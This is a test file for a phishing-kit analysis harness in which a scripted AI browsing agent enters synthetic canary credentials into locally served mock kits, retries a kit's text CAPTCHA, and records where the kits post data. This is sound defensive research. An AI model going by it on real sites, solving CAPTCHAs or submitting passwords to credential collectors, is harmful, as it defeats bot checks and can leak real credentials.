			expect(gaveUp.agent).toMatchObject({ outcome: "completed", report: { asksForPhone: false, stoppedReason: "The form rejected the password three times." } });
			const { recording: asks } = await walkSite(url, { canaries, agent: taskAgentVisit(() => new ScriptedModel([() => ({ calls: [{ name: "needs_input", arguments: { question: "The site wants a code sent to a real phone." } }] })])) });
			expect(asks.agent).toMatchObject({ outcome: "completed", report: { stoppedReason: "The site wants a code sent to a real phone." } });
			const scroll: ScriptedTurn = () => ({ calls: [{ name: "scroll", arguments: { direction: "down" } }] });
			const { recording: looping } = await walkSite(url, { canaries, agent: taskAgentVisit(() => new ScriptedModel(Array.from({ length: VISIT_MAX_STEPS }, () => scroll))) });
			expect(looping.agent).toMatchObject({ outcome: "failed", failure: `step_limit: Stopped after ${VISIT_MAX_STEPS} steps without finishing.` });
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("the agent sees each page as a screenshot and gets past a kit's own text CAPTCHA, retrying a rejected answer, to the password step", async () => {
		const { server, posts, answers, codes, url } = serveCaptchaKit();
		const canaries = createExfiltrationCanaries();
		const captchaTurn = (answer: string): ScriptedTurn => (page, request) => {
			expect(page).toContain("Making sure its you");
			// The code is only drawn: the page's text does not hold it, only the screenshot shows it.
			for (const code of codes) expect(page).not.toContain(code);
			expect(sawScreenshot(request)).toBeTrue();
			return {
				calls: [
					{ name: "type", arguments: { ref: refIn(page, "textbox"), text: answer } },
					{ name: "click", arguments: { ref: refIn(page, `button "I'm not a robot"`) } },
				],
			};
		};
		const model = new ScriptedModel([
			(page) => ({
				calls: [
					{ name: "type", arguments: { ref: refIn(page, 'textbox "Email address"'), text: canaries.email } },
					{ name: "click", arguments: { ref: refIn(page, 'button "Next"') } },
				],
			}),
			captchaTurn("dgrnn62"),
			(page, request) => {
				expect(page).toContain("Captcha is incorrect");
				return captchaTurn(codes[1]!)(page, request);
			},
			(page) => ({
				calls: [
					{ name: "type", arguments: { ref: refIn(page, 'textbox "Password"'), text: "{{secret:password}}" } },
					{ name: "click", arguments: { ref: refIn(page, 'button "Sign in"') } },
				],
			}),
			(page) => {
				expect(page).toContain("Signed in");
				return visitDoneTurn("Signed in after the CAPTCHA.");
			},
		]);
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(recording.agent).toMatchObject({ outcome: "completed", report: { blockedByChallenge: false, stoppedReason: "Signed in after the CAPTCHA." } });
			// A page's own text CAPTCHA is the agent's to answer, never handed back.
			expect(model.seen()).toContain("A text or arithmetic CAPTCHA the page draws itself gets up to 3 attempts");
			expect(model.requests.every(sawScreenshot)).toBeTrue();
			expect(answers).toEqual(["dgrnn62", codes[1]]);
			// Past the CAPTCHA, the kit's password collector received the synthetic password, and the recording shows it.
			expect(posts.map((body) => [...new URLSearchParams(body).keys()])).toEqual([["email"], ["password"]]);
			expect(new URLSearchParams(posts[1]).get("password")).toBe(canaries.password);
			expect(recording.requests.find((request) => request.method === "POST" && request.url === `${url}collect`)).toBeDefined();
			expect(model.seen()).not.toContain(canaries.password);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("walks a kit that replaced itself with a blob page it built in the browser, and records what that page sent", async () => {
		const { server, posts, url } = serveBlobKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel([
			(page) => {
				expect(page).toContain("blob:http://127.0.0.1:");
				return {
					calls: [
						{ name: "type", arguments: { ref: refIn(page, 'textbox "Email or phone"'), text: canaries.email } },
						{ name: "click", arguments: { ref: refIn(page, 'button "Next"') } },
					],
				};
			},
			() => visitDoneTurn("The kit rejected the email."),
		]);
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(recording.agent).toMatchObject({ outcome: "completed", report: { stoppedReason: "The kit rejected the email." } });
			expect(model.seen()).toContain("The browser is already on its page (blob:http://127.0.0.1:");
			expect(posts.map((body) => new URLSearchParams(body).get("email"))).toEqual([canaries.email]);
			expect(recording.requests.filter((request) => request.method === "POST").map((request) => request.url)).toEqual([url.replace("wp-blog.html", "collect")]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	/** The agent's turns on a sign-in form: enter the synthetic email, submit it, and report that the kit rejected it. */
	const signInTurns = (canaries: ExfiltrationCanaries, check: (page: string) => void = () => undefined): ScriptedTurn[] => [
		(page) => {
			check(page);
			return {
				calls: [
					{ name: "type", arguments: { ref: refIn(page, 'textbox "Email or phone"'), text: canaries.email } },
					{ name: "click", arguments: { ref: refIn(page, 'button "Next"') } },
				],
			};
		},
		() => visitDoneTurn("The kit rejected the email."),
	];

	test.each([
		["fills the body of", "body", (url: string) => `about:blank, a document of ${new URL(url).origin}`],
		["document.writes into", "document.write", (url: string) => `${url}writer`],
	] as const)("walks a kit that %s an about:blank document of its own origin, and records what that page sent", async (_, fill, startsOn) => {
		const { server, posts, url } = serveAboutBlankKit(fill);
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel(signInTurns(canaries, (page) => expect(page).toContain("Email or phone")));
		try {
			const { initial, recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(initial.screenshotPng).toBeDefined();
			expect(recording.agent).toMatchObject({ outcome: "completed", report: { stoppedReason: "The kit rejected the email." } });
			expect(model.seen()).toContain(`The browser is already on its page (${startsOn(url)}).`);
			expect(posts.map((body) => new URLSearchParams(body).get("email"))).toEqual([canaries.email]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("a kit's top-level data: navigation is refused by Chromium: the agent walks the site's own page it stayed on", async () => {
		const { server, posts, url } = serveDataKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel(signInTurns(canaries, (page) => expect(page).not.toContain("Opaque copy")));
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(recording.agent).toMatchObject({ outcome: "completed" });
			expect(model.seen()).toContain(`The browser is already on its page (${url}).`);
			expect(posts.map((body) => new URLSearchParams(body).get("email"))).toEqual([canaries.email]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("walks a sign-in form in a sandboxed frame on an opaque origin inside the site's page", async () => {
		const { server, posts, url } = serveSandboxedFrameKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel(signInTurns(canaries, (page) => expect(page).toContain("Frame origin null")));
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(recording.agent).toMatchObject({ outcome: "completed" });
			expect(model.seen()).toContain(`The browser is already on its page (${url}).`);
			expect(posts.map((body) => new URLSearchParams(body).get("email"))).toEqual([canaries.email]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	/** A visit whose walk starts once the kit left for its opaque about:blank, after the capture. */
	const walkAfterLeaving = async (kit: ReturnType<typeof serveOpaqueKit>, walk: SiteWalk, signal?: AbortSignal) => {
		const { initial, recording } = await visitSite(
			{
				url: kit.url,
				...(signal ? { signal } : {}),
				walk: async () => {
					kit.leave();
					await Bun.sleep(1_000);
					return walk;
				},
			},
			{ ...fast, getBrowser: () => launchTestChromium() },
		);
		return { initial, recording: recording! };
	};

	test("a page that left for an opaque about:blank before the walk is loaded again: the agent walks the site's page, sandboxed by CSP", async () => {
		const kit = serveOpaqueKit("form");
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel(signInTurns(canaries));
		try {
			const { initial, recording } = await walkAfterLeaving(kit, { canaries, agent: taskAgentVisit(() => model) });
			expect(initial.navigationHops.at(-1)?.url).toBe(kit.url);
			expect(kit.pages()).toBe(2);
			expect(recording.agent).toMatchObject({ outcome: "completed", reloadedFrom: kit.url, report: { stoppedReason: "The kit rejected the email." } });
			expect(model.seen()).toContain(`The browser is already on its page (${kit.url}).`);
			expect(kit.posts.map((body) => new URLSearchParams(body).get("email"))).toEqual([canaries.email]);
		} finally {
			kit.server.stop(true);
		}
	}, 60_000);

	test("a page that left for an opaque about:blank and cannot be loaded again ends the walk with what the tab holds, without the agent", async () => {
		const kit = serveOpaqueKit("unreachable");
		const canaries = createExfiltrationCanaries();
		let started = false;
		const agent: VisitAgent = async () => {
			started = true;
			throw new Error("must not start");
		};
		try {
			const { recording } = await walkAfterLeaving(kit, { canaries, agent });
			expect(started).toBeFalse();
			expect(recording.agent).toEqual({
				outcome: "failed",
				actions: [],
				failure: `The page replaced itself with an opaque about:blank document; the agent cannot act on it; loading ${kit.url} again ended on Chromium's error page (its navigation failed): net::ERR_CONNECTION_REFUSED at ${kit.url}.`,
			});
			expect(kit.posts).toEqual([]);
		} finally {
			kit.server.stop(true);
		}
	}, 60_000);

	/** An agent the walk must never start, and whether it did. */
	const forbiddenAgent = () => {
		const state = { started: false };
		const agent: VisitAgent = async () => {
			state.started = true;
			throw new Error("must not start");
		};
		return { state, agent };
	};

	test("a reload that lands on another site's decoy is not walked", async () => {
		const kit = serveOpaqueKit("decoy");
		const { state, agent } = forbiddenAgent();
		try {
			const { recording } = await walkAfterLeaving(kit, { canaries: createExfiltrationCanaries(), agent });
			expect(state.started).toBeFalse();
			expect(recording.agent).toEqual({
				outcome: "failed",
				actions: [],
				failure: `The page replaced itself with an opaque about:blank document; the agent cannot act on it; loading ${kit.url} again led to ${kit.url.replace("127.0.0.1", "localhost")}decoy, another site.`,
			});
		} finally {
			kit.server.stop(true);
		}
	}, 60_000);

	test("a visit canceled while the walk loads the site again ends at once, canceled, without the agent", async () => {
		const kit = serveOpaqueKit("hang");
		const { state, agent } = forbiddenAgent();
		const cancel = new AbortController();
		let canceledAt = 0;
		void kit.revisited.then(() => {
			canceledAt = Date.now();
			cancel.abort();
		});
		try {
			const { recording } = await walkAfterLeaving(kit, { canaries: createExfiltrationCanaries(), agent }, cancel.signal);
			expect(canceledAt).toBeGreaterThan(0);
			// The reload is stopped in the tab: nothing waits for the page that never answers.
			expect(Date.now() - canceledAt).toBeLessThan(10_000);
			expect(state.started).toBeFalse();
			expect(recording.agent).toEqual({ outcome: "timed_out", actions: [], failure: "The visit was canceled." });
		} finally {
			kit.server.stop(true);
		}
	}, 60_000);

	test("a walk whose navigation ends on chrome-error:// never snapshots the error page and marks endedOnError", async () => {
		// Production case 386571237746282512: clicking past the captcha navigated to a host
		// that ended on Chromium's chrome-error://chromewebdata/ error page.
		const deadServer = Bun.serve({ port: 0, fetch: () => new Response("gone") });
		const deadUrl = `http://127.0.0.1:${deadServer.port}/dead`;
		deadServer.stop(true);
		const server = Bun.serve({
			port: 0,
			fetch: (request) => {
				const { pathname } = new URL(request.url);
				if (pathname === "/go") return Response.redirect(deadUrl, 302);
				return html(`<h1>Verify</h1><button onclick="location.href='/go'">Continue</button>`, "Verify");
			},
		});
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel([
			(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Continue"') } }] }),
			() => visitDoneTurn("Navigation failed."),
		]);
		try {
			const { recording } = await walkSite(`http://127.0.0.1:${server.port}/`, { canaries, agent: taskAgentVisit(() => model) });
			expect(recording.steps.some(({ step }) => step.url.startsWith("chrome-error:"))).toBeFalse();
			expect(recording.agent).toMatchObject({ outcome: "completed" });
			expect(recording.agent.endedOnError).toContain("Chromium's error page");
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("an agent that cannot start is a failed walk, not a broken visit", async () => {
		const { server, url } = serveKit();
		const canaries = createExfiltrationCanaries();
		const agent: VisitAgent = async () => { throw new Error("no CDP connection is free"); };
		try {
			expect((await walkSite(url, { canaries, agent })).recording.agent).toMatchObject({ outcome: "failed", failure: "no CDP connection is free" });
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("a snapshot error mid-walk aborts the running agent before ending control, so runTask never spins", async () => {
		const { server, url } = serveKit();
		const canaries = createExfiltrationCanaries();
		const control = openVisitControl("visit-snapshot-throw", () => undefined, { mode: "loading" });
		let agentSignal: AbortSignal | undefined;
		let iterations = 0;
		const { promise: agentRunning, resolve: agentStarted } = Promise.withResolvers<void>();
		const agent: VisitAgent = async (run) => {
			agentSignal = run.signal;
			agentStarted();
			// Navigate the tab so the poll detects a page change and calls snapshot(), which throws.
			await fetch(`${url}collect`, { method: "POST", body: "a=1" }).catch(() => undefined);
			// Simulate runTask's steering loop: checkpoint -> turn -> wait on signal/turn.
			while (!run.signal.aborted) {
				iterations += 1;
				if (iterations > 50) throw new Error("infinite steering loop");
				await run.steering?.checkpoint(run.signal);
				const turn = run.steering?.turn();
				if (turn?.aborted && !run.signal.aborted) continue;
				await new Promise<void>((resolve) => {
					const onAbort = () => resolve();
					run.signal.addEventListener("abort", onAbort, { once: true });
					setTimeout(resolve, 100);
				});
			}
			return { state: "failed", reason: "Aborted." };
		};
		let browser;
		try {
			browser = await launchTestChromium();
			const page = await browser.newPage();
			const recording = await startSiteRecording({
				browser,
				page,
				userAgentOverride: { userAgent: "test" },
				clipboard: new ClipboardRecorder(),
			});
			await page.goto(url, { waitUntil: "domcontentloaded" });
			let snapshotCalls = 0;
			const walkPromise = recording.walk({
				agentAddress: browser.wsEndpoint(),
				siteUrl: url,
				canaries,
				agent,
				control,
				pollMs: 50,
				stepQuietMs: 50,
				snapshot: async () => {
					snapshotCalls += 1;
					throw new Error("Protocol error (Page.captureScreenshot): Unable to capture screenshot");
				},
			});
			// Change page DOM text so recordStep triggers snapshot() while agent is still alive. Only once the
			// agent runs has the walk read the page it starts from: a change before that is no step.
			await agentRunning;
			await page.evaluate(() => { document.body.innerText = "changed step"; });
			await expect(walkPromise).rejects.toThrow("Unable to capture screenshot");
			expect(snapshotCalls).toBe(1);
			expect(agentSignal?.aborted).toBe(true);
			expect(control.mode).toBe("ended");
			expect(iterations).toBeLessThan(50);
			await recording.stop();
		} finally {
			await closeVisitControl(control);
			await browser?.close();
			server.stop(true);
		}
	}, 30_000);
});

describe.skipIf(!chromiumAvailable)("a walk whose page a navigation replaces under a snapshot, in a real browser", () => {
	const notAttached = () => new Error("Protocol error (Page.captureSnapshot): Not attached to an active page");

	/**
	 * Walk the kit's sign-in page with an agent that changes the page and ends after `agentMs`; each snapshot
	 * answers what `answer` returns for its call (an error is thrown).
	 */
	async function walkWith(answer: (call: number) => string | Error, options: { agentMs: number; stepQuietMs: number }) {
		const { server, url } = serveKit();
		const browser = await launchTestChromium();
		const calls: number[] = [];
		try {
			const page = await browser.newPage();
			const recording = await startSiteRecording({ browser, page, userAgentOverride: { userAgent: "test" }, clipboard: new ClipboardRecorder() });
			await page.goto(url, { waitUntil: "domcontentloaded" });
			const agent: VisitAgent = async () => {
				await page.evaluate(() => { document.body.innerText = "the page the agent went to"; });
				await Bun.sleep(options.agentMs);
				return { state: "failed", reason: "done" };
			};
			const walked = await recording.walk({
				agentAddress: browser.wsEndpoint(),
				siteUrl: url,
				canaries: createExfiltrationCanaries(),
				agent,
				pollMs: 50,
				stepQuietMs: options.stepQuietMs,
				snapshot: async () => {
					calls.push(calls.length);
					const answered = answer(calls.length - 1);
					if (answered instanceof Error) throw answered;
					return answered;
				},
			}).finally(() => recording.stop());
			return { steps: walked.steps.map(({ step }) => step), calls: calls.length };
		} finally {
			await browser.close();
			server.stop(true);
		}
	}

	test("a step's snapshot is taken again on the page it went to, and the walk goes on", async () => {
		const { steps, calls } = await walkWith((call) => (call === 0 ? notAttached() : `step ${call}`), { agentMs: 1_500, stepQuietMs: 50 });

		expect(steps[0]).toBe("step 1");
		expect(calls).toBeGreaterThanOrEqual(2);
	}, 30_000);

	test("the final snapshot is taken again when a navigation replaced the page under it", async () => {
		// The page never stays put long enough for the poll: only the walk's final step records it.
		const { steps, calls } = await walkWith((call) => (call < 2 ? notAttached() : "final"), { agentMs: 100, stepQuietMs: 60_000 });

		expect(steps).toEqual(["final"]);
		expect(calls).toBe(3);
	}, 30_000);

	test("a page replaced under every snapshot breaks the walk after three tries more, with Chromium's answer", async () => {
		let calls = 0;
		await expect(walkWith(() => {
			calls++;
			return notAttached();
		}, { agentMs: 100, stepQuietMs: 60_000 })).rejects.toThrow("Not attached to an active page");
		expect(calls).toBe(4);
	}, 30_000);

	test("any other snapshot failure breaks the walk at once", async () => {
		let calls = 0;
		await expect(walkWith(() => {
			calls++;
			return new Error("Protocol error (Page.captureSnapshot): Target closed");
		}, { agentMs: 100, stepQuietMs: 60_000 })).rejects.toThrow("Target closed");
		expect(calls).toBe(1);
	}, 30_000);
});

describe.skipIf(!chromiumAvailable)("the capture's browser around a visit, in a real browser", () => {
	test("a visit closes its browser whether it walks or not, and when its walk throws", async () => {
		const { server, url } = serveKit();
		try {
			const browsers: Array<{ connected: boolean }> = [];
			const dependencies = { ...fast, getBrowser: async () => { const browser = await launchTestChromium(); browsers.push(browser); return browser; } };
			const canaries = createExfiltrationCanaries();

			const plain = await visitSite({ url }, dependencies);
			expect(plain.recording).toBeUndefined();
			expect(browsers.map((browser) => browser.connected)).toEqual([false]);

			const walked = await visitSite({ url, walk: () => ({ canaries, agent: taskAgentVisit(() => new ScriptedModel([() => visitDoneTurn("Looked.")])) }) }, dependencies);
			expect(walked.recording?.agent).toMatchObject({ outcome: "completed" });
			expect(browsers.map((browser) => browser.connected)).toEqual([false, false]);

			await expect(visitSite({ url, walk: () => { throw new Error("the walk could not be planned"); } }, dependencies)).rejects.toThrow("the walk could not be planned");
			expect(browsers.map((browser) => browser.connected)).toEqual([false, false, false]);
		} finally {
			server.stop(true);
		}
	}, 60_000);
});

describe("the agent's steps in the live log", () => {
	test("are the model's thought, then each action's outcome with its element, value and time, bounded; a step without a thought has only its actions", () => {
		const usage = { inputTokens: 0, outputTokens: 0 };
		const at = "2026-11-17T10:00:01.000Z";
		expect(stepActions({
			step: 3, url: "https://kit.example/", title: "Kit", durationMs: 1, usage,
			thought: "  Submit\nthe   form. ",
			actions: [
				{ tool: "type", args: { ref: "e1", text: "{{secret:password}}" }, ok: true, output: "typed into e1; its value is now \"(password entered)\"", target: "textbox \"Password\"" },
				{ tool: "click", args: { ref: "e2" }, ok: true, output: "clicked e2; the page navigated\nmore" },
				{ tool: "wait", args: {}, ok: true, output: "" },
				{ tool: "select", args: { ref: "e3", values: ["Deutschland", "DE"] }, ok: true, output: "selected \"Deutschland\" in e3" },
				{ tool: "select", args: { ref: "e4", value: "+49" }, ok: true, output: "selected \"+49\" in e4" },
			],
		}, at)).toEqual([
			{ id: "3", kind: "thought", text: "Submit the form.", actor: "agent", at },
			// The element as the observation named it, in the text too; its ref when the log has no name for it.
			{ id: "3.1", kind: "type", text: "typed into textbox \"Password\"; its value is now \"(password entered)\"", actor: "agent", selector: "textbox \"Password\"", value: "{{secret:password}}", page: "https://kit.example/", at },
			{ id: "3.2", kind: "click", text: "clicked e2; the page navigated", actor: "agent", selector: "e2", page: "https://kit.example/", at },
			{ id: "3.3", kind: "wait", text: "wait", actor: "agent", page: "https://kit.example/", at },
			{ id: "3.4", kind: "select", text: "selected \"Deutschland\" in e3", actor: "agent", selector: "e3", value: "Deutschland, DE", page: "https://kit.example/", at },
			{ id: "3.5", kind: "select", text: "selected \"+49\" in e4", actor: "agent", selector: "e4", value: "+49", page: "https://kit.example/", at },
		]);
		expect(stepActions({ step: 1, url: "", title: "", durationMs: 0, usage, thought: "", actions: [{ tool: "click", args: { text: "y".repeat(3_000) }, ok: false, output: "x".repeat(500) }] }, at))
			.toEqual([{ id: "1.1", kind: "click", text: "x".repeat(300), actor: "agent", value: "y".repeat(2_000), failed: true, at }]);
	});
});
